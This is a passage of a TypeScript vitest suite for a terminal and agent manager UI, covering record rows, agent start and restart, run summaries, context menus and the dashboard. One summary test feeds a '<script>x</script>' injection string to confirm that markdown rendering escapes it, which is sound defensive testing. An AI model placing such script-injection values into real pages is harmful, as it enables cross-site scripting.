    expect(p.querySelector(".chappa-record-run")?.textContent).toBe("last run · exit 0 · ran 1m 0s · ended 2 min ago");
    expect(api.getRecordRuns).toHaveBeenCalledWith("a1", 1);
    expect(p.querySelector(".chappa-record-tail-text")?.textContent).toBe("$ done\nbye");
    expect(recordRows(root)[0].classList.contains("active")).toBe(true);
    teardown(app, root);
  });

  it("a json agent's stored events tail renders as transcript blocks", async () => {
    const { api, root, app } = await mounted([agentRecord()]);
    vi.mocked(api.getRecordRuns).mockResolvedValue([
      {
        run_uuid: "r1",
        status: "exited",
        started_at_ms: 1000,
        tail_kind: "events",
        tail: [{ id: 5, seq: 1, ts: 0, kind: "text", payload: { text: "the answer" } }],
      },
    ]);
    recordRows(root)[0].click();
    await FLUSH();
    expect(pane(root).querySelector(".chappa-record-tail-events .chappa-transcript-text")?.textContent).toBe("the answer");
    teardown(app, root);
  });

  it("the primary action starts the record through start_record and the row binds in place", async () => {
    const { api, root, app } = await mounted([agentRecord()]);
    recordRows(root)[0].click();
    await FLUSH();
    pane(root).querySelector<HTMLButtonElement>(".chappa-record-action")!.click();
    await FLUSH();
    expect(api.startRecord).toHaveBeenCalledTimes(1);
    expect(vi.mocked(api.startRecord).mock.calls[0][0]).toBe("a1");
    expect(api.spawnAgent).not.toHaveBeenCalled();
    // Same one row in the section, now live, its panel in front.
    expect(wsAgentRows(root).length).toBe(1);
    expect(recordRows(root).length).toBe(0);
    const [termId, entry] = [...drive(app).entries][0];
    expect(entry.recordId).toBe("a1");
    expect(drive(app).activeId).toBe(termId);
    expect(pane(root).classList.contains("active")).toBe(false);
    // The broadcast for the same spawn arrives afterwards: still one row.
    drive(app).applyCreated({ term_id: termId, name: "claude", kind: "agent", project_id: null, agent_tool_id: 3, parent_process_id: null, record_id: "a1" });
    expect(wsAgentRows(root).length).toBe(1);
    teardown(app, root);
  });

  it("S and Enter on the focused card start the record; a second press while starting does not double-start", async () => {
    const { api, root, app } = await mounted([agentRecord()]);
    recordRows(root)[0].click();
    await FLUSH();
    key(pane(root), { key: "s" });
    key(pane(root), { key: "Enter" });
    await FLUSH();
    expect(api.startRecord).toHaveBeenCalledTimes(1);
    teardown(app, root);

    const second = await mounted([shellRecord()]);
    recordRows(second.root)[0].click();
    await FLUSH();
    key(pane(second.root), { key: "Enter" });
    await FLUSH();
    expect(second.api.startRecord).toHaveBeenCalledWith("t1", expect.anything());
    teardown(second.app, second.root);
  });

  it("Ctrl+T on the card opens the AGENTS add menu of the row's scope", async () => {
    const { root, app } = await mounted([agentRecord(), agentRecord({ record_id: "pa", name: "proj-agent", project_id: 1 })], {
      project: true,
    });
    const wsMenu = root.querySelector<HTMLElement>(".chappa-workspace-agents .chappa-new-agent-menu")!;
    const projMenu = root.querySelector<HTMLElement>(".chappa-project-agents .chappa-new-agent-menu")!;
    root.querySelector<HTMLElement>(".chappa-workspace-agent-list .chappa-record-row")!.click();
    await FLUSH();
    key(pane(root), { key: "t", ctrlKey: true });
    expect(wsMenu.style.display).toBe("block");
    expect(projMenu.style.display).toBe("none");
    wsMenu.style.display = "none";
    root.querySelector<HTMLElement>(".chappa-project-agents .chappa-record-row")!.click();
    await FLUSH();
    key(pane(root), { key: "t", ctrlKey: true });
    expect(projMenu.style.display).toBe("block");
    expect(wsMenu.style.display).toBe("none");
    teardown(app, root);
  });

  it("a created event whose record matches a stopped row binds it in place (row count unchanged)", async () => {
    const { root, app } = await mounted([agentRecord(), shellRecord()]);
    expect(wsAgentRows(root).length).toBe(1);
    expect(root.querySelectorAll(".chappa-rail-list .chappa-rail-item").length).toBe(1);
    drive(app).applyCreated({ term_id: 77, name: "claude", kind: "agent", project_id: null, agent_tool_id: 3, parent_process_id: null, record_id: "a1" });
    drive(app).applyCreated({ term_id: 78, name: "pwsh", kind: "terminal", project_id: null, agent_tool_id: null, parent_process_id: null, record_id: "t1" });
    expect(wsAgentRows(root).length).toBe(1);
    expect(root.querySelectorAll(".chappa-rail-list .chappa-rail-item").length).toBe(1);
    expect(recordRows(root).length).toBe(0);
    expect(drive(app).entries.get(77)?.recordId).toBe("a1");
    teardown(app, root);
  });

  it("the mount reconcile binds a live terminal to its record (one row)", async () => {
    const { api } = stubApi();
    vi.mocked(api.listRecords).mockResolvedValue([agentRecord({ status: "running", term_id: 90 })]);
    vi.mocked(api.listTerminals).mockResolvedValue([
      { id: 90, name: "claude", status: "running", exit_code: null, cols: 80, rows: 24, seq: 1, kind: "agent", project_id: null, agent_tool_id: 3, record_id: "a1" },
    ]);
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    expect(wsAgentRows(root).length).toBe(1);
    expect(recordRows(root).length).toBe(0);
    expect(root.querySelector(".chappa-workspace-agents .chappa-subsection-count")?.textContent).toBe("1/1");
    teardown(app, root);
  });

  it("closing a recorded row leaves a stopped row and fronts its card", async () => {
    const { root, app } = await mounted([]);
    drive(app).applyCreated({ term_id: 50, name: "claude", kind: "agent", project_id: null, agent_tool_id: 3, parent_process_id: null, record_id: "a9" });
    drive(app).applyCreated({ term_id: 51, name: "temp", kind: "agent", project_id: null, agent_tool_id: 3, parent_process_id: null, record_id: null });
    drive(app).activeId = 50;
    drive(app).dropEntry(50, false);
    drive(app).dropEntry(51, false);
    const rows = wsAgentRows(root);
    expect(rows.length).toBe(1);
    expect(rows[0].classList.contains("chappa-record-row")).toBe(true);
    expect(rows[0].title).toBe("claude (stopped)");
    expect(pane(root).classList.contains("active")).toBe(true);
    expect(pane(root).querySelector(".chappa-record-title")?.textContent).toBe("claude is stopped");
    teardown(app, root);
  });

  it("an exited recorded panel keeps its output with the frozen strip above it, whose start restarts the record", async () => {
    const { api, root, app } = await mounted([agentRecord()]);
    recordRows(root)[0].click();
    await FLUSH();
    pane(root).querySelector<HTMLButtonElement>(".chappa-record-action")!.click();
    await FLUSH();
    const [termId, entry] = [...drive(app).entries][0];
    const strip = root.querySelector<HTMLElement>(".chappa-frozen-strip")!;
    expect(strip.classList.contains("shown")).toBe(false);
    drive(app).entries.set(termId, railReducer(entry, { type: "status", status: "failed", exitCode: 1, at: 61_000 }));
    drive(app).renderRail();
    expect(strip.classList.contains("shown")).toBe(true);
    expect(strip.querySelector(".chappa-frozen-strip-text")?.textContent).toBe("failed · code 1 · 2 min ago");
    // The panel stays in front: the strip never covers it, and no card.
    expect(entry.host.classList.contains("active")).toBe(true);
    expect(pane(root).classList.contains("active")).toBe(false);
    const start = strip.querySelector<HTMLButtonElement>(".chappa-frozen-strip-start")!;
    expect(start.textContent).toBe("▶ Start new session");
    start.click();
    await FLUSH();
    expect(api.startRecord).toHaveBeenCalledTimes(2);
    // The exited panel gave way to the new one; still one row.
    expect(drive(app).entries.has(termId)).toBe(false);
    expect(wsAgentRows(root).length).toBe(1);
    expect(strip.classList.contains("shown")).toBe(false);
    teardown(app, root);
  });

  it("an exited ephemeral shell shows the strip with nothing to start", async () => {
    const { root, app } = await mounted([]);
    await app.newShell();
    await FLUSH();
    const [id, entry] = [...drive(app).entries][0];
    drive(app).entries.set(id, railReducer(entry, { type: "status", status: "exited", exitCode: 0 }));
    drive(app).renderRail();
    const strip = root.querySelector<HTMLElement>(".chappa-frozen-strip")!;
    expect(strip.querySelector(".chappa-frozen-strip-text")?.textContent).toBe("exited · code 0");
    expect(strip.querySelector<HTMLElement>(".chappa-frozen-strip-start")!.style.display).toBe("none");
    teardown(app, root);
  });

  /** A `term://summary` payload. */
  const summaryEvent = (over: Partial<ipc.TerminalSummaryEvent>): ipc.TerminalSummaryEvent => ({
    event: "term://summary",
    term_id: 0,
    seq: 0,
    record_id: "a1",
    run_uuid: "r1",
    summary: "done",
    summary_source: "osc",
    ...over,
  });

  it("a run summary renders on the card above the tail, marks the stopped row, and follows term://summary", async () => {
    const base = agentRecord();
    const { api, root, app } = await mounted([
      { ...base, last_run: { ...base.last_run!, summary: "## Review\n- **2** findings\n<script>x</script>", summary_source: "mcp" } },
    ]);
    vi.mocked(api.getRecordRuns).mockResolvedValue([
      { ...base.last_run!, tail: ["$ review", "2 findings"], summary: "## Review\n- **2** findings\n<script>x</script>", summary_source: "mcp" },
    ]);
    const marker = recordRows(root)[0].querySelector<HTMLElement>(".chappa-rail-summary");
    expect(marker?.textContent).toBe("≡");
    expect(marker?.title).toBe("Review");
    recordRows(root)[0].click();
    await FLUSH();
    const block = pane(root).querySelector<HTMLElement>(".chappa-record-summary")!;
    expect(block.querySelector(".chappa-summary-label")?.textContent).toBe("Summary");
    expect(block.querySelector(".chappa-summary-source")?.textContent).toBe("mcp");
    expect(block.querySelector(".chappa-summary-ended")?.textContent).toBe("ended 2 min ago");
    expect(block.querySelector(".chappa-md h2")?.textContent).toBe("Review");
    expect(block.querySelector(".chappa-md strong")?.textContent).toBe("2");
    expect(block.querySelector("script")).toBeNull();
    expect(block.textContent).toContain("<script>x</script>");
    expect(pane(root).querySelector(".chappa-record-tail-text")?.textContent).toBe("$ review\n2 findings");
    const kids = [...pane(root).children];
    expect(kids.indexOf(block)).toBeLessThan(kids.indexOf(pane(root).querySelector(".chappa-record-tail")!));

    // A newer post for the same run (from another window's live terminal)
    // redraws the block in place, no reload.
    app.applySummary(summaryEvent({ term_id: 77, summary: "# Final\nall green", summary_source: "osc" }));
    expect(block.querySelector(".chappa-md h1")?.textContent).toBe("Final");
    expect(block.querySelector(".chappa-summary-source")?.textContent).toBe("osc");
    expect(recordRows(root)[0].querySelector<HTMLElement>(".chappa-rail-summary")?.title).toBe("Final");
    expect(vi.mocked(api.getRecordRuns)).toHaveBeenCalledTimes(1);
    teardown(app, root);
  });

  it("a record without a summary shows no block and no marker", async () => {
    const { root, app } = await mounted([agentRecord()]);
    expect(recordRows(root)[0].querySelector(".chappa-rail-summary")).toBeNull();
    recordRows(root)[0].click();
    await FLUSH();
    expect(pane(root).querySelector(".chappa-record-summary")?.childNodes.length).toBe(0);
    teardown(app, root);
  });

  it("the frozen strip shows the run's summary collapsed and expands it over the output; a restart drops it", async () => {
    const { root, app } = await mounted([agentRecord()]);
    recordRows(root)[0].click();
    await FLUSH();
    pane(root).querySelector<HTMLButtonElement>(".chappa-record-action")!.click();
    await FLUSH();
    const [termId] = [...drive(app).entries][0];
    // Posted while running, on the way out.
    app.applySummary(summaryEvent({ term_id: termId, run_uuid: "r2", summary: "All done\n- 3 files" }));
    const entry = drive(app).entries.get(termId)!;
    expect(entry.summary).toEqual({ text: "All done\n- 3 files", source: "osc" });
    drive(app).entries.set(termId, railReducer(entry, { type: "status", status: "exited", exitCode: 0, at: 61_000 }));
    drive(app).renderRail();
    const strip = root.querySelector<HTMLElement>(".chappa-frozen-strip")!;
    const toggle = strip.querySelector<HTMLButtonElement>(".chappa-frozen-strip-summary")!;
    expect(strip.querySelector(".chappa-frozen-strip-text")?.textContent).toBe("exited · code 0 · 2 min ago");
    expect(toggle.textContent).toBe("Summary ▸ All done");
    toggle.click();
    expect(strip.classList.contains("expanded")).toBe(true);
    expect(strip.querySelector(".chappa-frozen-summary .chappa-md li")?.textContent).toBe("3 files");
    // The output stays underneath: the panel is still the active pane.
    expect(entry.host.classList.contains("active")).toBe(true);
    expect(pane(root).classList.contains("active")).toBe(false);
    // A rail re-render keeps it open; the record's newest run has it too.
    drive(app).renderRail();
    expect(strip.classList.contains("expanded")).toBe(true);
    // Dead → live is a new run: its summary starts empty.
    const dead = drive(app).entries.get(termId)!;
    const revived = railReducer(dead, { type: "status", status: "starting", exitCode: null });
    expect(revived.summary).toBeNull();
    expect(railReducer(entry, { type: "status", status: "running", exitCode: null }).summary).toEqual(entry.summary);
    teardown(app, root);
  });

  it("a stopped child agent nests under its parent's stopped row", async () => {
    const { root, app } = await mounted([
      agentRecord({ record_id: "p", name: "parent" }),
      agentRecord({ record_id: "c", name: "child", agent: { ...agentRecord().agent!, parent_record_id: "p" } }),
    ]);
    const rows = wsAgentRows(root);
    expect(rows.map((r) => r.querySelector(".chappa-rail-name")?.textContent)).toEqual(["parent", "child"]);
    expect(rows[1].classList.contains("chappa-rail-child")).toBe(true);
    teardown(app, root);
  });

  describe("agent row context menu", () => {
    const menu = (root: HTMLElement): HTMLElement => root.querySelector<HTMLElement>(".chappa-agent-menu")!;
    /** The menu's top-level rows in order: item labels, `---` for a separator. */
    const menuItems = (root: HTMLElement): string[] =>
      [...menu(root).children].map((el) =>
        el.classList.contains("chappa-row-menu-sep")
          ? "---"
          : (el.querySelector("button") ?? (el as HTMLElement)).textContent ?? "",
      );
    const item = (root: HTMLElement, action: string): HTMLButtonElement =>
      menu(root).querySelector<HTMLButtonElement>(`:scope > button[data-action="${action}"], :scope > div > button[data-action="${action}"]`)!;
    const rightClick = (el: HTMLElement): void => {
      el.dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: 5, clientY: 5 }));
    };

    it("a stopped agent offers Start; a live one Stop · Restart; both in the same order", async () => {
      const { root, app } = await mounted([agentRecord()]);
      rightClick(recordRows(root)[0]);
      expect(menu(root).style.display).toBe("block");
      expect(menuItems(root)).toEqual([
        "Start",
        "---",
        "Add to favorites",
        "Rename agent…",
        "Disable automatic renaming",
        "---",
        "Notification level ▸",
        "---",
        "Add ▸",
        "---",
        "Remove agent",
      ]);
      expect(item(root, "remove").disabled).toBe(false);

      // The same record, now live with an unread bell: Stop · Restart and
      // the dismiss entry; Remove is listed but disabled until it is stopped.
      drive(app).applyCreated({ term_id: 60, name: "claude", kind: "agent", project_id: null, agent_tool_id: 3, parent_process_id: null, record_id: "a1" });
      const entry = drive(app).entries.get(60)!;
      drive(app).entries.set(60, railReducer({ ...entry, status: "running" }, { type: "bell" }));
      drive(app).renderRail();
      rightClick(wsAgentRows(root)[0]);
      expect(menuItems(root)).toEqual([
        "Stop",
        "Restart",
        "---",
        "Add to favorites",
        "Rename agent…",
        "Disable automatic renaming",
        "---",
        "Notification level ▸",
        "Dismiss unread alert",
        "---",
        "Add ▸",
        "---",
        "Remove agent",
      ]);
      expect(item(root, "remove").disabled).toBe(true);
      // Dismiss clears the row's badge.
      item(root, "dismiss").click();
      expect(drive(app).entries.get(60)!.bell).toBe(false);
      expect(menu(root).style.display).toBe("none");
      teardown(app, root);
    });

    it("the model: an exited terminal still attached offers Start, an ephemeral agent only Stop", () => {
      const rec = { termId: 7, name: "claude", agent: { favorite: true, disableAutoRename: true } };
      const exited = agentMenuEntries(rec, { status: "exited", exitCode: 1, bell: false });
      expect(exited.filter((e) => e.type === "item").map((e) => (e as { label: string }).label)).toEqual([
        "Start",
        "Remove from favorites",
        "Rename agent…",
        "Enable automatic renaming",
        "Remove agent",
      ]);
      const ephemeral = agentMenuEntries(null, { status: "running", exitCode: null, bell: false });
      const enabled = ephemeral.filter((e) => e.type !== "separator" && !e.disabled).map((e) => (e as { label: string }).label);
      expect(enabled).toEqual(["Stop", "Add ▸"]);
    });

    it("Stop closes the live terminal, Start and Restart go through start_record", async () => {
      const { api, root, app } = await mounted([agentRecord()]);
      rightClick(recordRows(root)[0]);
      item(root, "start").click();
      await FLUSH();
      expect(api.startRecord).toHaveBeenCalledTimes(1);
      const [termId] = [...drive(app).entries.keys()];
      drive(app).entries.set(termId, { ...drive(app).entries.get(termId)!, status: "running" });
      drive(app).renderRail();

      rightClick(wsAgentRows(root)[0]);
      item(root, "restart").click();
      await FLUSH();
      expect(api.closeTerminal).toHaveBeenCalledWith(termId);
      expect(api.startRecord).toHaveBeenCalledTimes(2);
      expect(drive(app).entries.has(termId)).toBe(false);
      expect(wsAgentRows(root).length).toBe(1);

      const [next] = [...drive(app).entries.keys()];
      drive(app).entries.set(next, { ...drive(app).entries.get(next)!, status: "running" });
      drive(app).renderRail();
      rightClick(wsAgentRows(root)[0]);
      item(root, "stop").click();
      await FLUSH();
      expect(api.closeTerminal).toHaveBeenCalledWith(next);
      // The record stays: a stopped row again.
      expect(recordRows(root).length).toBe(1);
      teardown(app, root);
    });

    it("the notification submenu checks the current level and a pick writes the record", async () => {
      const { api, root, app } = await mounted([
        agentRecord({ agent: { ...agentRecord().agent!, notification_level: "important" } }),
      ]);
      rightClick(recordRows(root)[0]);
      item(root, "level").click();
      const sub = menu(root).querySelector<HTMLElement>('.chappa-row-submenu[data-action="level"]')!;
      expect(sub.classList.contains("open")).toBe(true);
      const rows = [...sub.querySelectorAll<HTMLButtonElement>("button")];
      expect(rows.map((b) => b.textContent)).toEqual(["Inherit (All)", "All", "✓Important", "None"]);
      expect(sub.querySelector('[data-checked="true"]')?.getAttribute("data-level")).toBe("important");
      sub.querySelector<HTMLButtonElement>('[data-level="none"]')!.click();
      expect(api.updateAgentRecord).toHaveBeenCalledWith("a1", { notification_level: "none" });
      expect(menu(root).style.display).toBe("none");
      // The checkmark follows on the next open.
      rightClick(recordRows(root)[0]);
      item(root, "level").click();
      expect(menu(root).querySelector('[data-checked="true"]')?.getAttribute("data-level")).toBe("none");
      // Inherit clears the override (null on the wire).
      menu(root).querySelector<HTMLButtonElement>('[data-level="inherit"]')!.click();
      expect(api.updateAgentRecord).toHaveBeenLastCalledWith("a1", { notification_level: null });
      teardown(app, root);
    });

    it("the favorite toggle writes the record, stars the row and sorts it first", async () => {
      const { api, root, app } = await mounted([
        agentRecord({ record_id: "a0", name: "first" }),
        agentRecord({ record_id: "a1", name: "second" }),
      ]);
      const names = (): (string | null)[] => wsAgentRows(root).map((r) => r.querySelector(".chappa-rail-name")!.textContent);
      expect(names()).toEqual(["first", "second"]);
      rightClick(wsAgentRows(root)[1]);
      item(root, "favorite").click();
      expect(api.updateAgentRecord).toHaveBeenCalledWith("a1", { favorite: true });
      expect(names()).toEqual(["second", "first"]);
      expect(wsAgentRows(root)[0].querySelector(".chappa-agent-star")?.textContent).toBe("★");
      rightClick(wsAgentRows(root)[0]);
      expect(item(root, "favorite").textContent).toBe("Remove from favorites");
      teardown(app, root);
    });

    it("a refused favorite write reverts the row", async () => {
      const { api, root, app } = await mounted([agentRecord()], { app: { showError: async () => {} } });
      vi.mocked(api.updateAgentRecord).mockRejectedValueOnce(new Error("disk full"));
      rightClick(recordRows(root)[0]);
      item(root, "favorite").click();
      await FLUSH();
      expect(recordRows(root)[0].querySelector(".chappa-agent-star")).toBeNull();
      teardown(app, root);
    });

    it("rename writes the record name with automatic renaming off, renames the live row, and holds against OSC titles", async () => {
      const prompts: string[] = [];
      const { api, root, app } = await mounted([agentRecord()], {
        app: {
          promptAgentName: async (current) => {
            prompts.push(current);
            return "  reviewer ";
          },
        },
      });
      drive(app).applyCreated({ term_id: 61, name: "claude", kind: "agent", project_id: null, agent_tool_id: 3, parent_process_id: null, record_id: "a1" });
      const title = (drive(app) as unknown as { applyTitle: (p: ipc.TerminalEventDto) => void }).applyTitle.bind(app);
      title({ term_id: 61, title: "busy" } as ipc.TerminalEventDto);
      expect(wsAgentRows(root)[0].querySelector(".chappa-rail-name")?.textContent).toBe("busy");
      rightClick(wsAgentRows(root)[0]);
      item(root, "rename").click();
      await FLUSH();
      expect(prompts).toEqual(["claude"]);
      expect(api.updateAgentRecord).toHaveBeenCalledWith("a1", { name: "reviewer", disable_auto_rename: true });
      expect(wsAgentRows(root)[0].querySelector(".chappa-rail-name")?.textContent).toBe("reviewer");
      expect(drive(app).entries.get(61)!.name).toBe("reviewer");
      // Automatic renaming is off now: a later OSC title is ignored.
      title({ term_id: 61, title: "busy again" } as ipc.TerminalEventDto);
      expect(wsAgentRows(root)[0].querySelector(".chappa-rail-name")?.textContent).toBe("reviewer");
      rightClick(wsAgentRows(root)[0]);
      expect(item(root, "auto-rename").textContent).toBe("Enable automatic renaming");
      item(root, "auto-rename").click();
      expect(api.updateAgentRecord).toHaveBeenLastCalledWith("a1", { disable_auto_rename: false });
      title({ term_id: 61, title: "busy again" } as ipc.TerminalEventDto);
      expect(wsAgentRows(root)[0].querySelector(".chappa-rail-name")?.textContent).toBe("busy again");
      teardown(app, root);
    });

    it("remove confirms, then removes the record through remove_record and the row is gone", async () => {
      const asked: Array<[string, boolean]> = [];
      let answer = false;
      const { api, root, app } = await mounted([agentRecord()], {
        app: {
          confirmRemoveAgent: async (name, live) => {
            asked.push([name, live]);
            return answer;
          },
        },
      });
      rightClick(recordRows(root)[0]);
      item(root, "remove").click();
      await FLUSH();
      expect(asked).toEqual([["claude", false]]);
      expect(api.removeRecord).not.toHaveBeenCalled();
      expect(recordRows(root).length).toBe(1);

      // A live agent cannot be removed: the entry is disabled and a click
      // asks nothing.
      answer = true;
      drive(app).applyCreated({ term_id: 62, name: "claude", kind: "agent", project_id: null, agent_tool_id: 3, parent_process_id: null, record_id: "a1" });
      drive(app).entries.set(62, { ...drive(app).entries.get(62)!, status: "running" });
      drive(app).renderRail();
      rightClick(wsAgentRows(root)[0]);
      expect(item(root, "remove").disabled).toBe(true);
      item(root, "remove").click();
      await FLUSH();
      expect(asked.length).toBe(1);
      expect(api.removeRecord).not.toHaveBeenCalled();
      expect(wsAgentRows(root).length).toBe(1);

      // Once it has exited (panel still attached), Remove is back; the row
      // goes without turning into a stopped row.
      drive(app).entries.set(62, { ...drive(app).entries.get(62)!, status: "exited", exitCode: 0 });
      drive(app).renderRail();
      rightClick(wsAgentRows(root)[0]);
      item(root, "remove").click();
      await FLUSH();
      expect(asked[1]).toEqual(["claude", false]);
      expect(api.removeRecord).toHaveBeenCalledWith("a1");
      expect(wsAgentRows(root).length).toBe(0);
      expect(drive(app).entries.has(62)).toBe(false);
      expect(root.querySelector(".chappa-workspace-agents .chappa-subsection-count")?.textContent).toBe("0/0");
      teardown(app, root);
    });

    it("a stopped record with a saved session lists Resume last session after Start and resumes through resume_record", async () => {
      const { api, root, app } = await mounted([resumableRecord()], { tools: [resumableTool()] });
      rightClick(recordRows(root)[0]);
      expect(menuItems(root).slice(0, 3)).toEqual(["Start", "Resume last session (wxyz)", "---"]);
      expect(item(root, "resume").disabled).toBe(false);
      item(root, "resume").click();
      await FLUSH();
      await FLUSH();
      expect(api.resumeRecord).toHaveBeenCalledTimes(1);
      expect(vi.mocked(api.resumeRecord).mock.calls[0][0]).toBe("a1");
      expect(api.startRecord).not.toHaveBeenCalled();
      teardown(app, root);
    });

    it("a failed last run leaves the menu's Resume on the session before it", async () => {
      const { root, app } = await mounted([hiddenSession()], { tools: [resumableTool()] });
      rightClick(recordRows(root)[0]);
      expect(menuItems(root).slice(0, 3)).toEqual(["Start", "Resume last session (wxyz)", "---"]);
      teardown(app, root);
    });

    it("Add ▸ offers the row's scope: a project agent adds to its project, a workspace agent to the workspace", async () => {
      const tool = dockerTool(3);
      const { api, root, app } = await mounted(
        [agentRecord(), agentRecord({ record_id: "pa", name: "proj-agent", project_id: 1 })],
        { project: true, tools: [tool] },
      );
      const openAdd = (row: HTMLElement): HTMLElement => {
        rightClick(row);
        item(root, "add").click();
        return menu(root).querySelector<HTMLElement>('.chappa-row-submenu[data-action="add"]')!;
      };
      const labels = (sub: HTMLElement): (string | null)[] =>
        [...sub.querySelectorAll<HTMLButtonElement>(":scope > button, :scope > div > button")].map((b) => b.textContent);

      // The project agent: its project's command editor, a project shell
      // and a spawn into the project.
      let sub = openAdd(root.querySelector<HTMLElement>(".chappa-project-agents .chappa-record-row")!);
      expect(labels(sub)).toEqual(["Command…", "Terminal", "Agent ▸"]);
      sub.querySelector<HTMLButtonElement>(".chappa-agent-add-agent-toggle")!.click();
      await FLUSH();
      const tools = sub.querySelector<HTMLElement>(".chappa-row-submenu.chappa-agent-add-agent")!;
      expect(tools.classList.contains("open")).toBe(true);
      tools.querySelector<HTMLButtonElement>(`[data-tool-id="${tool.id}"]`)!.click();
      await FLUSH();
      expect(api.spawnAgent).toHaveBeenCalledTimes(1);
      expect(vi.mocked(api.spawnAgent).mock.calls[0][0]).toMatchObject({ agent_tool_id: 3, project_id: 1 });
      expect(vi.mocked(api.spawnAgent).mock.calls[0][0].parent_process_id ?? null).toBeNull();

      sub = openAdd(root.querySelector<HTMLElement>(".chappa-project-agents .chappa-record-row")!);
      sub.querySelector<HTMLButtonElement>(".chappa-agent-add-terminal")!.click();
      await FLUSH();
      expect(vi.mocked(api.createTerminal).mock.calls.at(-1)![0]).toMatchObject({ projectId: 1, spec: expect.objectContaining({ cwd: "/home/dev/app" }) });

      // The workspace agent: the workspace command editor and a plain shell.
      const promptWorkspaceCommand = vi.fn(async () => null);
      const ws = await mounted([agentRecord()], { app: { promptWorkspaceCommand } });
      sub = (() => {
        rightClick(recordRows(ws.root)[0]);
        ws.root.querySelector<HTMLButtonElement>('.chappa-agent-menu button[data-action="add"]')!.click();
        return ws.root.querySelector<HTMLElement>('.chappa-agent-menu .chappa-row-submenu[data-action="add"]')!;
      })();
      expect(labels(sub)).toEqual(["Command…", "Terminal", "Agent ▸"]);
      sub.querySelector<HTMLButtonElement>(".chappa-agent-add-command")!.click();
      await FLUSH();
      expect(promptWorkspaceCommand).toHaveBeenCalledWith(null, "Add command");
      expect(ws.api.saveProjectProcess).not.toHaveBeenCalled();
      rightClick(recordRows(ws.root)[0]);
      ws.root.querySelector<HTMLButtonElement>('.chappa-agent-menu button[data-action="add"]')!.click();
      ws.root.querySelector<HTMLButtonElement>(".chappa-agent-menu .chappa-agent-add-terminal")!.click();
      await FLUSH();
      expect(vi.mocked(ws.api.createTerminal).mock.calls.at(-1)![0]?.projectId).toBeUndefined();
      teardown(ws.app, ws.root);
      teardown(app, root);
    });

    it("an agent's own level wins over its project's default in the notification decision", async () => {
      const { root, app } = await mounted([
        agentRecord({ agent: { ...agentRecord().agent!, notification_level: "none" } }),
      ]);
      drive(app).applyCreated({ term_id: 63, name: "claude", kind: "agent", project_id: null, agent_tool_id: 3, parent_process_id: null, record_id: "a1" });
      const level = (app as unknown as { levelForEntry: (e: RailEntry) => string }).levelForEntry(drive(app).entries.get(63)!);
      expect(level).toBe("none");
      teardown(app, root);
    });

    describe("from the ACTIVE list", () => {
      const activeRowsOf = (root: HTMLElement): HTMLElement[] => [
        ...root.querySelectorAll<HTMLElement>(".chappa-active-row"),
      ];
      /** A live agent on terminal 60 carrying a bell: an ACTIVE terminal row. */
      async function liveBelledAgent() {
        const m = await mounted([agentRecord()]);
        drive(m.app).applyCreated({ term_id: 60, name: "claude", kind: "agent", project_id: null, agent_tool_id: 3, parent_process_id: null, record_id: "a1" });
        const entry = drive(m.app).entries.get(60)!;
        drive(m.app).entries.set(60, railReducer({ ...entry, status: "running" }, { type: "bell" }));
        drive(m.app).renderRail();
        (m.app as unknown as { renderActiveSection: () => void }).renderActiveSection();
        return m;
      }

      it("right-click opens the agent row's own menu, and its Restart restarts that agent", async () => {
        const { api, root, app } = await liveBelledAgent();
        rightClick(wsAgentRows(root)[0]);
        const home = menuItems(root);
        expect(home[0]).toBe("Stop");
        menu(root).style.display = "none";

        const active = activeRowsOf(root);
        expect(active.length).toBe(1);
        expect(active[0].dataset.kind).toBe("terminal");
        rightClick(active[0]);
        expect(menu(root).style.display).toBe("block");
        expect(menuItems(root)).toEqual(home);

        item(root, "restart").click();
        await FLUSH();
        expect(api.closeTerminal).toHaveBeenCalledWith(60);
        expect(api.startRecord).toHaveBeenCalledTimes(1);
        teardown(app, root);
      });

      it("a row whose agent terminal is gone opens nothing", async () => {
        const { root, app } = await liveBelledAgent();
        const [row] = activeRowsOf(root);
        drive(app).entries.delete(60);
        rightClick(row);
        expect(menu(root).style.display).not.toBe("block");
        teardown(app, root);
      });
    });
  });

  describe("the dashboard", () => {
    const dash = (root: HTMLElement): HTMLElement => root.querySelector<HTMLElement>(".chappa-dashboard")!;
    const openDash = (root: HTMLElement): void => root.querySelector<HTMLButtonElement>(".chappa-dashboard-open")!.click();
    const card = (root: HTMLElement, k: string): HTMLElement =>
      dash(root).querySelector<HTMLElement>(`.chappa-dash-card[data-key="${k}"]`)!;
    const groupCards = (root: HTMLElement, g: string): string[] =>
      [...dash(root).querySelectorAll<HTMLElement>(`[data-group="${g}"] .chappa-dash-card`)].map((c) => c.dataset.key!);
    const actionLabels = (el: HTMLElement): Array<string | null> =>
      [...el.querySelectorAll<HTMLButtonElement>(".chappa-dash-action")].map((b) => b.textContent);
    /** Adopt a live terminal for record `a1` and mark it running. */
    function liveA1(app: App, termId = 40): void {
      drive(app).applyCreated({ term_id: termId, name: "claude", kind: "agent", project_id: null, agent_tool_id: 3, parent_process_id: null, record_id: "a1" });
      const entries = drive(app).entries;
      entries.set(termId, railReducer(entries.get(termId)!, { type: "status", status: "running", exitCode: null }));
      drive(app).renderRail();
    }

    it("the ACTIVE header's grid button opens the page in the stack; Back and Escape return to the panel it covered", async () => {
      const { root, app } = await mounted([agentRecord()]);
      await app.newShell();
      await FLUSH();
      const shellId = drive(app).activeId;
      expect(shellId).not.toBeNull();
      const btn = root.querySelector<HTMLButtonElement>(".chappa-active-header .chappa-dashboard-open")!;
      expect(btn.querySelector("svg")).not.toBeNull();
      btn.click();
      expect(dash(root).classList.contains("active")).toBe(true);
      expect(dash(root).parentElement?.classList.contains("chappa-stack")).toBe(true);
      expect(drive(app).activeId).toBeNull();
      expect(btn.classList.contains("open")).toBe(true);
      expect(dash(root).querySelector(".chappa-dash-header")?.firstElementChild?.classList.contains("chappa-dash-back")).toBe(true);
      expect(dash(root).querySelector(".chappa-dash-back")?.textContent).toBe("←");
      expect(dash(root).querySelector(".chappa-dash-header .chappa-page-title")?.textContent).toBe("Dashboard");
      expect(dash(root).querySelector(".chappa-dash-back")?.getAttribute("aria-label")).toMatch(/^Back to “.+”$/);
      dash(root).querySelector<HTMLButtonElement>(".chappa-dash-back")!.click();
      expect(dash(root).classList.contains("active")).toBe(false);
      expect(btn.classList.contains("open")).toBe(false);
      expect(drive(app).activeId).toBe(shellId);
      // The button toggles; Escape leaves too.
      btn.click();
      btn.click();
      expect(dash(root).classList.contains("active")).toBe(false);
      btn.click();
